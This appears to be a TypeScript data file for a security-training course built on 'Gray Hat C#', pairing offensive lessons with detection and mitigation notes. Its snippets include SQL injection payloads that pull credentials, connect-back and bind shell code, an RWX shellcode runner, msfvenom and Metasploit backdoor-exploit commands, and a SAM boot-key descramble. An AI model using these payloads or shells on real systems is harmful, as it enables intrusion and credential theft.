        body: "Arachni floods the app with mutated parameters and payloads — a clear spike in 4xx/5xx and injection-marker patterns. WAF rules and rate-limits catch it, while fixing the underlying XSS/SQLi (encoding + parameterization) removes the findings entirely.",
        callout: { kind: "defense", text: "WAF + rate-limit the payload flood; remediate root-cause XSS/SQLi so scoped xss*/sql* checks come back clean." },
      },
    },
  },
  {
    id: "D13",
    chapterId: "gh-cs-c13",
    moduleCode: "D13",
    order: 1,
    title: "Decompiling and Reversing Managed Assemblies",
    summary: "Use Mono.Cecil and ICSharpCode.Decompiler to read and rewrite IL, and monodis --userstrings/--method to disassemble — a dirty C# decompiler.",
    atomIds: ["d13-cecil", "d13-decompiler", "d13-monodis"],
    beats: {
      concept: {
        heading: ".NET assemblies carry their own source map",
        body: "Managed binaries keep rich metadata, so they reverse cleanly. <span class=\"mono\">Mono.Cecil</span> reads and rewrites the type system and IL; <span class=\"mono\">ICSharpCode.Decompiler</span> turns IL back into readable C#; <span class=\"mono\">monodis</span> with <span class=\"mono\">--userstrings</span> and <span class=\"mono\">--method</span> dumps embedded strings and per-method IL. Together they make a dirty decompiler.",
      },
      manualDo: {
        heading: "Enumerate types and IL with Cecil",
        body: "Load the assembly, walk its types and methods, and read each instruction — the basis for both analysis and patching.",
        block: { lang: "csharp", label: "Decompiler.cs", code: "var asm = AssemblyDefinition.ReadAssembly(\"target.exe\");\nforeach (var t in asm.MainModule.Types)\n  foreach (var m in t.Methods)\n    if (m.HasBody)\n      foreach (var i in m.Body.Instructions) Console.WriteLine(i);" },
      },
      automate: {
        heading: "Recover C# and dump strings",
        body: "Run the ICSharpCode decompiler to recover source, and use monodis to pull embedded user strings and a specific method's IL for quick triage.",
        block: { lang: "bash", code: "monodis --userstrings target.exe\nmonodis --method=Program::Main target.exe\n# + ICSharpCode.Decompiler -> full C# reconstruction" },
      },
      defend: {
        heading: "Raising the cost of reversing",
        body: "Because managed code decompiles cleanly, obfuscation, string encryption and strong-name signing raise the attacker's cost and detect tampering. Never ship secrets in an assembly — Cecil/monodis will surface any hard-coded credential.",
        callout: { kind: "defense", text: "Obfuscate + strong-name sign released assemblies and keep secrets out of binaries; assume any embedded string is recoverable." },
      },
    },
  },
  {
    id: "D14",
    chapterId: "gh-cs-c14",
    moduleCode: "D14",
    order: 1,
    title: "Reading Offline Registry Hives",
    summary: "Parse the regf header and nk/vk/ri/lf/lh cells of an offline SYSTEM hive, then descramble the boot key from JD/Skew1/GBG/Data.",
    atomIds: ["d14-regf", "d14-cells", "d14-bootkey"],
    beats: {
      concept: {
        heading: "A hive is a flat cell database",
        body: "A Windows registry hive starts with a <span class=\"mono\">regf</span> header pointing at the root cell, after which everything is a graph of cells: <span class=\"mono\">nk</span> (keys), <span class=\"mono\">vk</span> (values) and the <span class=\"mono\">ri/lf/lh</span> subkey lists that link them. Parsing these offline lets you read a SYSTEM hive with no live registry — the path to the boot key that ultimately unlocks the SAM.",
      },
      manualDo: {
        heading: "Read the regf header and root nk",
        body: "Validate the <span class=\"mono\">regf</span> magic, follow the root-cell offset, and confirm an <span class=\"mono\">nk</span> signature before walking subkeys.",
        block: { lang: "csharp", label: "Hive.cs", code: "var fs = File.OpenRead(\"SYSTEM\");\nvar hdr = new byte[4]; fs.Read(hdr,0,4);\nif (Encoding.ASCII.GetString(hdr) != \"regf\") throw new Exception(\"not a hive\");\nfs.Seek(0x24, SeekOrigin.Begin);\nint rootOffset = ReadInt32(fs); // -> root nk cell" },
      },
      automate: {
        heading: "Descramble the boot key",
        body: "Read the class-name bytes of the four keys <span class=\"mono\">JD / Skew1 / GBG / Data</span> under <span class=\"mono\">CurrentControlSet\\Control\\Lsa</span>, concatenate, then apply the fixed permutation to recover the scrambled boot key.",
        block: { lang: "csharp", code: "var scrambled = ReadClassName(\"JD\") + ReadClassName(\"Skew1\") + ReadClassName(\"GBG\") + ReadClassName(\"Data\");\nbyte[] perm = {0x8,0x5,0x4,0x2,0xb,0x9,0xd,0x3,0x0,0x6,0x1,0xc,0xe,0xa,0xf,0x7};\nvar bootkey = new byte[16];\nfor (int i=0;i<16;i++) bootkey[i] = FromHex(scrambled)[perm[i]];" },
        callout: { kind: "warn", text: "Boot-key extraction is a step toward offline SAM/credential recovery. Use only on lab hives you are authorized to analyze." },
      },
      defend: {
        heading: "Protecting the boot key and SAM",
        body: "Offline hive parsing assumes an attacker already has the files, so the defense is keeping them away: full-disk encryption (BitLocker), restricting SYSTEM/SAM access, and detecting volume-shadow-copy / raw-hive theft that precedes this technique.",
        callout: { kind: "defense", text: "Full-disk encryption + tight ACLs on SYSTEM/SAM; alert on shadow-copy creation and raw hive reads that signal offline credential theft." },
      },
    },
  },
];

export const csharpAtoms: Atom[] = [
  // ── D1 ──
  mkAtom({ id: "d1-iface", lessonId: "D1", skillNodeId: "sn-cs-fund", kind: "concept", title: "Interfaces & delegates", chapter: 1, listingRef: "Ch.1", exact: "delegate int Op(int a, int b);", explainer: "Interfaces and delegate function pointers are the abstraction primitives the later tool libraries (Session/Manager) are built on.", difficulty: "beginner", state: "captured", xp: 25, srs: true }),
  mkAtom({ id: "d1-pinvoke", lessonId: "D1", skillNodeId: "sn-cs-fund", kind: "codeListing", title: "P/Invoke a native export (DllImport)", chapter: 1, listingRef: "Listing 1-x", exact: "[DllImport(\"libc\")] static extern int printf(string f);", explainer: "DllImport lets managed C# call unmanaged exports (printf on Linux, MessageBox on Windows) — the gateway to native interop used throughout the book.", difficulty: "beginner", state: "captured", xp: 50, srs: true, mitigation: "Static-scan untrusted assemblies for DllImport / native exports; managed LOB code rarely needs raw interop.", ethics: false }),
  mkAtom({ id: "d1-idisposable", lessonId: "D1", skillNodeId: "sn-cs-fund", kind: "concept", title: "IDisposable + using", chapter: 1, listingRef: "Ch.1", exact: "using (var c = new TcpClient()) { }", explainer: "Deterministically release unmanaged handles (sockets, native memory) the runtime won't reclaim for you.", difficulty: "beginner", state: "captured", xp: 25, srs: true }),
  mkAtom({ id: "d1-mcs", lessonId: "D1", skillNodeId: "sn-cs-fund", kind: "command", title: "Compile cross-platform with mcs", chapter: 1, listingRef: "Ch.1", exact: "mcs Program.cs -out:tool.exe && mono tool.exe", explainer: "The Mono C# compiler builds the same source to a portable assembly that runs under the Mono runtime on Linux.", difficulty: "beginner", state: "available", xp: 30, srs: false }),

  // ── D2 ──
  mkAtom({ id: "d2-getfuzz", lessonId: "D2", skillNodeId: "sn-cs-webfuzz", kind: "technique", title: "Raw-socket GET fuzzer with SQLi taint", chapter: 2, listingRef: "Ch.2", exact: "GET /cgi-bin/badstore.cgi?searchquery='&action=search HTTP/1.1", explainer: "Mutate each parameter with a single-quote taint over a raw TcpClient stream and grep the response for a DB error.", difficulty: "intermediate", state: "available", xp: 70, srs: true, mitigation: "Parameterized queries + WAF signatures on ' / UNION bursts neutralize this.", ethics: true }),
  mkAtom({ id: "d2-union", lessonId: "D2", skillNodeId: "sn-cs-webfuzz", kind: "codeListing", title: "UNION column-balance + CONCAT exfil", chapter: 2, listingRef: "Listing 2-x", exact: "' UNION SELECT 1,CONCAT(login,0x3a,passwd),3,4,5 FROM userdb-- -", explainer: "Increment columns until the error clears, then exfiltrate creds via CONCAT into a reflected column and lift them with a regex.", difficulty: "advanced", state: "available", xp: 110, srs: false, mitigation: "Prepared statements make UNION injection impossible; alert on UNION SELECT in query strings.", ethics: true, oracle: { mode: "assertion", match: "set_equality", field: "creds", expected: ["AAAA:eicar"], normalize: ["sort", "unique"] } }),
  mkAtom({ id: "d2-blind", lessonId: "D2", skillNodeId: "sn-cs-webfuzz", kind: "technique", title: "Boolean-blind RLIKE/CASE/ORD/MID", chapter: 2, listingRef: "Ch.2", exact: "' OR 1=(CASE WHEN ORD(MID(passwd,1,1))>77 THEN 1 ELSE 0 END)-- -", explainer: "When errors are suppressed, extract data one character at a time by binary-searching ORD(MID(...)) through a true/false oracle.", difficulty: "advanced", state: "available", xp: 100, srs: true, mitigation: "Parameterization removes the oracle; DB anomaly detection flags the binary-search request pattern.", ethics: true }),
  mkAtom({ id: "d2-xsstaint", lessonId: "D2", skillNodeId: "sn-cs-webfuzz", kind: "technique", title: "Reflected-XSS taint marker", chapter: 2, listingRef: "Ch.2", exact: "searchquery=<xss>", explainer: "Inject a unique <xss> marker and check whether it returns un-encoded in the body to confirm reflected XSS.", difficulty: "intermediate", state: "available", xp: 60, srs: true, mitigation: "Context-aware output encoding neutralizes reflection; CSP limits impact.", ethics: true }),

  // ── D3 ──
  mkAtom({ id: "d3-wsdl", lessonId: "D3", skillNodeId: "sn-cs-soap", kind: "codeListing", title: "WSDL parse via XPath", chapter: 3, listingRef: "Listing 3-x", exact: "doc.SelectNodes(\"//wsdl:operation\", ns)", explainer: "Walk the WSDL with XPath to enumerate every operation and its parameters — the attack-surface map the fuzzer drives.", difficulty: "intermediate", state: "available", xp: 70, srs: true, mitigation: "Restrict WSDL exposure and schema-validate inbound envelopes.", ethics: false }),
  mkAtom({ id: "d3-soapenv", lessonId: "D3", skillNodeId: "sn-cs-soap", kind: "codeListing", title: "LINQ-to-XML SOAP envelope w/ GUID marker", chapter: 3, listingRef: "Listing 3-x", exact: "new XElement(soap + \"Envelope\", new XElement(soap + \"Body\", ...))", explainer: "Build SOAP envelopes with LINQ-to-XML and tag each parameter with a unique GUID so reflections are unambiguous.", difficulty: "intermediate", state: "available", xp: 65, srs: false, mitigation: "Strict XSD validation rejects unexpected payloads at the boundary.", ethics: false }),
  mkAtom({ id: "d3-soapfuzz", lessonId: "D3", skillNodeId: "sn-cs-soap", kind: "technique", title: "SOAP SQLi fuzzer", chapter: 3, listingRef: "Ch.3", exact: "<param>'</param> -> inspect SOAP fault for SQLException", explainer: "Substitute a SQLi taint per parameter, POST the envelope, and inspect the SOAP fault/body for a database error.", difficulty: "advanced", state: "available", xp: 95, srs: true, mitigation: "Parameterize backend queries; alert on SOAP-fault spikes and malformed envelopes.", ethics: true }),

  // ── D4 ── (payloads: ethics + tierUnlock)
  mkAtom({ id: "d4-connectback", lessonId: "D4", skillNodeId: "sn-cs-payload", kind: "codeListing", title: "Connect-back command shell", chapter: 4, listingRef: "Listing 4-x", exact: "new TcpClient(\"172.16.10.5\", 4444)", explainer: "Dial home and bridge a shell process to the socket so an interactive session survives outbound-only firewalls.", difficulty: "advanced", state: "available", xp: 120, srs: false, mitigation: "Default-deny egress + EDR on server processes spawning a shell.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "d4-bind", lessonId: "D4", skillNodeId: "sn-cs-payload", kind: "technique", title: "Bind & UDP shells", chapter: 4, listingRef: "Ch.4", exact: "var l = new TcpListener(IPAddress.Any, 4444); l.Start();", explainer: "A bind shell listens on the victim and a UDP variant trades reliability for a quieter footprint.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "Inbound firewalling blocks bind shells; alert on unexpected listeners.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "d4-runner", lessonId: "D4", skillNodeId: "sn-cs-payload", kind: "codeListing", title: "Shellcode runner (VirtualAlloc + Marshal + delegate)", chapter: 4, listingRef: "Listing 4-x", exact: "VirtualAlloc(IntPtr.Zero, len, 0x3000, 0x40)", explainer: "Map RWX memory, Marshal.Copy shellcode in, cast to a delegate and invoke — posix_memalign + mprotect is the Linux equivalent.", difficulty: "advanced", state: "available", xp: 140, srs: false, mitigation: "W^X/DEP and EDR on RWX-allocate-then-execute defeats the runner.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "d4-msfvenom", lessonId: "D4", skillNodeId: "sn-cs-payload", kind: "toolInvocation", title: "msfvenom C# shellcode", chapter: 4, listingRef: "Ch.4", exact: "msfvenom -p linux/x64/exec CMD=id -f csharp -o sc.cs", explainer: "Generate position-independent shellcode in a C#-ready format for the runner to stage.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "AV/EDR signatures common msfvenom stubs; behavioral detection catches staging.", ethics: true, tierUnlock: true }),

  // ── D5 ──
  mkAtom({ id: "d5-session", lessonId: "D5", skillNodeId: "sn-cs-nessus", kind: "codeListing", title: "NessusSession token auth + SSL callback", chapter: 5, listingRef: "Listing 5-x", exact: "ServicePointManager.ServerCertificateValidationCallback = (s,c,ch,e) => true;", explainer: "Authenticate to /session for an X-Cookie token and accept the self-signed lab cert via the validation callback.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Audit API-token session creation; allowlist sanctioned scanner hosts.", ethics: false }),
  mkAtom({ id: "d5-scan", lessonId: "D5", skillNodeId: "sn-cs-nessus", kind: "toolInvocation", title: "NessusManager create/launch/poll", chapter: 5, listingRef: "Ch.5", exact: "POST /scans  ->  POST /scans/{id}/launch  ->  GET /scans/{id}", explainer: "Create a scan from a template, launch it, and poll status until completed before pulling results.", difficulty: "intermediate", state: "available", xp: 75, srs: false, mitigation: "Alert on out-of-window scan launches via the API.", ethics: false }),
  mkAtom({ id: "d5-results", lessonId: "D5", skillNodeId: "sn-cs-nessus", kind: "codeListing", title: "Parse Nessus JSON results", chapter: 5, listingRef: "Listing 5-x", exact: "JObject.Parse(json)[\"vulnerabilities\"]", explainer: "Deserialize the JSON result set into vulnerability records for reporting and downstream pivoting.", difficulty: "intermediate", state: "available", xp: 55, srs: true, mitigation: "Treat result exfil as a signal; restrict who can read scan output.", ethics: false }),

  // ── D6 ──
  mkAtom({ id: "d6-session", lessonId: "D6", skillNodeId: "sn-cs-nexpose", kind: "codeListing", title: "NexposeSession XML login + Mono TLS", chapter: 6, listingRef: "Listing 6-x", exact: "<LoginRequest user-id='admin' password='lab' />", explainer: "POST a LoginRequest for a session-id, working around Mono's TLS negotiation quirks with the appliance.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Restrict the API to known operator hosts; rotate appliance creds.", ethics: false }),
  mkAtom({ id: "d6-site", lessonId: "D6", skillNodeId: "sn-cs-nexpose", kind: "toolInvocation", title: "NexposeManager site create + scan", chapter: 6, listingRef: "Ch.6", exact: "<SiteSaveRequest>...<range from='172.16.10.1' to='172.16.10.254'/>...", explainer: "Define the lab scan range as a site, then kick a site scan over the XML API.", difficulty: "intermediate", state: "available", xp: 75, srs: false, mitigation: "Rate-flag the scan probe burst; allowlist the scanner source.", ethics: false }),
  mkAtom({ id: "d6-report", lessonId: "D6", skillNodeId: "sn-cs-nexpose", kind: "codeListing", title: "Download multipart PDF report", chapter: 6, listingRef: "Listing 6-x", exact: "File.WriteAllBytes(\"nexpose.pdf\", ExtractPdfPart(multipart))", explainer: "Request a PDF report and extract the PDF bytes from the multipart response body.", difficulty: "intermediate", state: "available", xp: 60, srs: true, mitigation: "Audit report-download events; bulk generation can signal credential abuse.", ethics: false }),

  // ── D7 ──
  mkAtom({ id: "d7-sslstream", lessonId: "D7", skillNodeId: "sn-cs-openvas", kind: "codeListing", title: "OMP over SslStream (OpenVASSession)", chapter: 7, listingRef: "Listing 7-x", exact: "new SslStream(tcp.GetStream(), false, (s,c,ch,e) => true)", explainer: "Wrap a raw TcpClient in an SslStream and authenticate with a framed <authenticate> OMP command.", difficulty: "advanced", state: "available", xp: 85, srs: false, mitigation: "Restrict OMP (9390) to the scanner host; alert on unexpected authenticate commands.", ethics: false }),
  mkAtom({ id: "d7-task", lessonId: "D7", skillNodeId: "sn-cs-openvas", kind: "toolInvocation", title: "OpenVASManager create target+task", chapter: 7, listingRef: "Ch.7", exact: "<create_target>...<hosts>172.16.10.0/24</hosts>...</create_target>", explainer: "Register the lab range as a target and build a task against it via framed OMP XML.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Allowlist the scanner; rate-flag the probe burst.", ethics: false }),
  mkAtom({ id: "d7-poll", lessonId: "D7", skillNodeId: "sn-cs-openvas", kind: "codeListing", title: "Framed-XML progress poll", chapter: 7, listingRef: "Listing 7-x", exact: "while (mgr.Progress(task) < 100) Thread.Sleep(5000);", explainer: "Parse framed-XML get_tasks responses to poll scan progress to 100% before pulling results.", difficulty: "intermediate", state: "available", xp: 55, srs: true, mitigation: "Scan completion and result reads are auditable scanner events.", ethics: false }),

  // ── D8 ── (sandbox = defensive; EICAR only)
  mkAtom({ id: "d8-session", lessonId: "D8", skillNodeId: "sn-cs-cuckoo", kind: "codeListing", title: "CuckooSession REST base", chapter: 8, listingRef: "Listing 8-x", exact: "http://172.16.10.40:8090/tasks/create/file", explainer: "Wrap Cuckoo's REST-JSON base URL; the Manager builds requests against the /tasks endpoints.", difficulty: "intermediate", state: "available", xp: 50, srs: false }),
  mkAtom({ id: "d8-submit", lessonId: "D8", skillNodeId: "sn-cs-cuckoo", kind: "toolInvocation", title: "Multipart EICAR submit + poll", chapter: 8, listingRef: "Ch.8", exact: "new MultipartFormDataContent { file=eicar.com } -> /tasks/create/file", explainer: "Upload the harmless EICAR test file as multipart and poll /tasks/view/{id} until reported.", difficulty: "intermediate", state: "available", xp: 65, srs: false, mitigation: "Gate sandbox submissions; only defanged/EICAR samples are permitted.", ethics: false }),
  mkAtom({ id: "d8-report", lessonId: "D8", skillNodeId: "sn-cs-cuckoo", kind: "codeListing", title: "Retrieve report signatures", chapter: 8, listingRef: "Listing 8-x", exact: "rpt[\"signatures\"]", explainer: "Pull the JSON report and read the signatures the sandbox flagged to feed detection/IOCs.", difficulty: "intermediate", state: "available", xp: 55, srs: true, mitigation: "Pipe signatures/IOCs into detection; flag VM-evasion behaviors.", ethics: false }),

  // ── D9 ── (sqlmap automation: ethics)
  mkAtom({ id: "d9-session", lessonId: "D9", skillNodeId: "sn-cs-sqlmap", kind: "codeListing", title: "SqlmapSession /task/new", chapter: 9, listingRef: "Listing 9-x", exact: "GET http://172.16.10.20:8775/task/new", explainer: "Create a sqlmap REST-JSON task and capture the taskid that the Manager configures.", difficulty: "intermediate", state: "available", xp: 60, srs: false, mitigation: "Parameterized queries neutralize sqlmap; WAF UA/payload signatures catch the run.", ethics: true }),
  mkAtom({ id: "d9-task", lessonId: "D9", skillNodeId: "sn-cs-sqlmap", kind: "toolInvocation", title: "SqlmapManager set option + start + poll", chapter: 9, listingRef: "Ch.9", exact: "/option/{id}/set -> /scan/{id}/start -> /scan/{id}/status", explainer: "Push the target URL/options into the task, start the scan, and poll status until terminated.", difficulty: "intermediate", state: "available", xp: 75, srs: false, mitigation: "DB anomaly detection flags the AND 1=1 / SLEEP payload pattern.", ethics: true }),
  mkAtom({ id: "d9-pivot", lessonId: "D9", skillNodeId: "sn-cs-sqlmap", kind: "technique", title: "Fuzzer → sqlmap auto-pivot", chapter: 9, listingRef: "Ch.9", exact: "if (fuzzer.IsVulnerable(url)) sqlmap.Scan(url);", explainer: "Hand a URL your D2 fuzzer flagged straight into sqlmap to confirm and enumerate the injection automatically.", difficulty: "advanced", state: "available", xp: 100, srs: true, mitigation: "Remediate root-cause SQLi; alert on chained fuzz-then-sqlmap traffic from one source.", ethics: true }),

  // ── D10 ── (AV automation = defensive)
  mkAtom({ id: "d10-engine", lessonId: "D10", skillNodeId: "sn-cs-clamav", kind: "codeListing", title: "libclamav P/Invoke engine lifecycle", chapter: 10, listingRef: "Listing 10-x", exact: "[DllImport(\"libclamav\")] static extern int cl_init(uint opts);", explainer: "P/Invoke cl_init/cl_engine_new/cl_engine_compile to build a scanning engine from C#.", difficulty: "advanced", state: "available", xp: 85, srs: false, mitigation: "Keep signatures current with freshclam; AV automation is defensive plumbing.", ethics: false }),
  mkAtom({ id: "d10-scan", lessonId: "D10", skillNodeId: "sn-cs-clamav", kind: "codeListing", title: "cl_scanfile with bitmask options (EICAR)", chapter: 10, listingRef: "Listing 10-x", exact: "cl_scanfile(\"eicar.com\", ref name, ref scanned, eng, ref opts)", explainer: "Scan a file with a scan-options bitmask; the EICAR string is the safe positive that proves the path.", difficulty: "advanced", state: "available", xp: 75, srs: false, mitigation: "Scan-on-write and alert on any FOUND verdict.", ethics: false }),
  mkAtom({ id: "d10-clamd", lessonId: "D10", skillNodeId: "sn-cs-clamav", kind: "toolInvocation", title: "clamd TCP daemon SCAN", chapter: 10, listingRef: "Ch.10", exact: "SCAN /samples/eicar.com\\n", explainer: "Talk to the clamd daemon over TCP and read the FOUND/OK verdict — no native bindings needed for a managed agent.", difficulty: "intermediate", state: "available", xp: 55, srs: true, mitigation: "Restrict clamd (3310) to local agents; layer behavioral detection over signature AV.", ethics: false }),

  // ── D11 ── (Metasploit exploit: ethics + tierUnlock)
  mkAtom({ id: "d11-session", lessonId: "D11", skillNodeId: "sn-cs-msf", kind: "codeListing", title: "MetasploitSession MSGPACK auth.login", chapter: 11, listingRef: "Listing 11-x", exact: "Pack(\"auth.login\", \"msf\", \"lab\") -> POST /api/", explainer: "Serialize an auth.login call with MSGPACK to msfrpcd and capture the RPC token.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "Restrict msfrpcd to operator hosts; audit RPC auth.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "d11-exploit", lessonId: "D11", skillNodeId: "sn-cs-msf", kind: "toolInvocation", title: "UnrealIRCd backdoor module.execute", chapter: 11, listingRef: "Ch.11", exact: "module.execute exploit unix/irc/unreal_ircd_3281_backdoor RHOST=172.16.10.51", explainer: "Set RHOST/payload and execute the UnrealIRCd 3.2.8.1 backdoor against Metasploitable 2 to spawn a root session.", difficulty: "advanced", state: "available", xp: 140, srs: false, mitigation: "Patch/replace the trojaned UnrealIRCd; IDS-signature the backdoor trigger.", ethics: true, tierUnlock: true, oracle: { mode: "flag", flagHash: "sha256:unreal_ircd_root_pwn3d" } }),
  mkAtom({ id: "d11-shell", lessonId: "D11", skillNodeId: "sn-cs-msf", kind: "codeListing", title: "Read root shell over RPC session", chapter: 11, listingRef: "Listing 11-x", exact: "mgr.SessionWrite(sid, \"id\\n\"); mgr.SessionRead(sid)", explainer: "Write to and read from the resulting RPC session to confirm id returns uid=0(root).", difficulty: "advanced", state: "available", xp: 110, srs: false, mitigation: "EDR-alert on an IRC daemon spawning a shell and anomalous outbound sessions.", ethics: true, tierUnlock: true }),

  // ── D12 ──
  mkAtom({ id: "d12-rest", lessonId: "D12", skillNodeId: "sn-cs-arachni", kind: "toolInvocation", title: "ArachniHTTP scoped REST scan", chapter: 12, listingRef: "Ch.12", exact: "POST /scans {\"url\":\"http://172.16.10.60\",\"checks\":[\"xss*\",\"sql*\"]}", explainer: "Start a REST scan scoped to the XSS and SQLi check families against the lab DVGA target.", difficulty: "intermediate", state: "available", xp: 75, srs: false, mitigation: "WAF + rate-limit the payload flood; remediate root-cause XSS/SQLi.", ethics: true }),
  mkAtom({ id: "d12-dispatch", lessonId: "D12", skillNodeId: "sn-cs-arachni", kind: "codeListing", title: "ArachniRPC dispatcher instance", chapter: 12, listingRef: "Listing 12-x", exact: "rpc.DispatcherDispatch() -> rpc.ServiceScan(inst, target, checks)", explainer: "Request a scanner instance from the MSGPACK-RPC dispatcher and run a scoped scan on it.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "Restrict the dispatcher RPC port to operator hosts.", ethics: true }),
  mkAtom({ id: "d12-issues", lessonId: "D12", skillNodeId: "sn-cs-arachni", kind: "codeListing", title: "Stream live issue digests", chapter: 12, listingRef: "Listing 12-x", exact: "foreach (var d in rpc.IssueDigests(inst)) ...", explainer: "Poll issue digests as the scanner discovers findings to report vectors in real time.", difficulty: "intermediate", state: "available", xp: 55, srs: true, mitigation: "Active-scan noise spikes 4xx/5xx; alert on injection-marker bursts.", ethics: false }),

  // ── D13 ──
  mkAtom({ id: "d13-cecil", lessonId: "D13", skillNodeId: "sn-cs-decompile", kind: "codeListing", title: "Mono.Cecil read IL", chapter: 13, listingRef: "Listing 13-x", exact: "AssemblyDefinition.ReadAssembly(\"target.exe\")", explainer: "Load an assembly and walk its types/methods/instructions — the basis for analysis and IL patching.", difficulty: "advanced", state: "available", xp: 85, srs: false, mitigation: "Obfuscate + strong-name sign releases to raise reversing cost and detect tampering.", ethics: false }),
  mkAtom({ id: "d13-decompiler", lessonId: "D13", skillNodeId: "sn-cs-decompile", kind: "toolInvocation", title: "ICSharpCode.Decompiler -> C#", chapter: 13, listingRef: "Ch.13", exact: "new CSharpDecompiler(asm, settings).DecompileWholeModuleAsString()", explainer: "Recover readable C# from IL — managed metadata makes the reconstruction nearly source-faithful.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Assume any shipped assembly is fully recoverable; keep secrets out of binaries.", ethics: false }),
  mkAtom({ id: "d13-monodis", lessonId: "D13", skillNodeId: "sn-cs-decompile", kind: "command", title: "monodis --userstrings/--method", chapter: 13, listingRef: "Ch.13", exact: "monodis --userstrings target.exe && monodis --method=Program::Main target.exe", explainer: "Dump embedded user strings and a specific method's IL for quick triage of a managed binary.", difficulty: "intermediate", state: "available", xp: 50, srs: true, mitigation: "String-encrypt sensitive constants; monodis surfaces any plaintext.", ethics: false }),

  // ── D14 ──
  mkAtom({ id: "d14-regf", lessonId: "D14", skillNodeId: "sn-cs-registry", kind: "codeListing", title: "Parse regf header + root nk", chapter: 14, listingRef: "Listing 14-x", exact: "if (Encoding.ASCII.GetString(hdr) != \"regf\") throw ...", explainer: "Validate the regf magic and follow the root-cell offset to the root nk before walking subkeys.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Full-disk encryption keeps offline hives unreadable to an attacker.", ethics: false }),
  mkAtom({ id: "d14-cells", lessonId: "D14", skillNodeId: "sn-cs-registry", kind: "codeListing", title: "nk/vk/ri/lf/lh cell parsing", chapter: 14, listingRef: "Listing 14-x", exact: "switch (sig) { case \"nk\": ... case \"vk\": ... case \"lf\": ... }", explainer: "Walk the cell graph: nk keys, vk values, and ri/lf/lh subkey lists that link them.", difficulty: "advanced", state: "available", xp: 85, srs: false, mitigation: "Tight ACLs on SYSTEM/SAM; alert on raw hive reads.", ethics: false }),
  mkAtom({ id: "d14-bootkey", lessonId: "D14", skillNodeId: "sn-cs-registry", kind: "technique", title: "Boot-key descramble (JD/Skew1/GBG/Data)", chapter: 14, listingRef: "Ch.14", exact: "perm = {8,5,4,2,11,9,13,3,0,6,1,12,14,10,15,7}", explainer: "Concatenate the class-name bytes of JD/Skew1/GBG/Data and apply the fixed permutation to recover the boot key — the step toward offline SAM decryption.", difficulty: "advanced", state: "available", xp: 120, srs: true, mitigation: "BitLocker + shadow-copy/raw-hive-read alerting prevents offline credential theft.", ethics: true, tierUnlock: true }),
];

type MkAtomArgs = {
  id: string; lessonId: string; skillNodeId: string; kind: Atom["kind"]; title: string;
  chapter: number; listingRef?: string; exact: string; explainer: string;
  difficulty: Atom["difficulty"]; state: Atom["state"]; xp: number; srs: boolean;
  mitigation?: string; ethics?: boolean; tierUnlock?: boolean; oracle?: Atom["oracleSpec"]; triple?: Atom["triple"];
};

function mkAtom(a: MkAtomArgs): Atom {
  const offensive = a.kind === "technique" || a.kind === "toolInvocation" || a.kind === "codeListing";
  return {
    id: a.id,
    lessonId: a.lessonId,
    skillNodeId: a.skillNodeId,
    kind: a.kind,
    title: a.title,
    sourceCitation: { bookSlug: "gray-hat-csharp", chapter: a.chapter, listingRef: a.listingRef },
    exactArtifact: a.exact,
    oracleSpec: a.oracle ?? null,
    explainer: a.explainer,
    mitigationNote: a.mitigation ?? (offensive ? "Carries a required detection/mitigation note in the Defend beat." : undefined),
    ethicsGateFlag: a.ethics ?? false,
    tierUnlockFlag: a.tierUnlock ?? false,
    toolVerbatim: true,
    gradeOnly: a.oracle ? "deterministic" : "rubric_only",
    srsEligible: a.srs,
    difficulty: a.difficulty,
    state: a.state,
    xp: a.xp,
    triple: a.triple,
  };
}
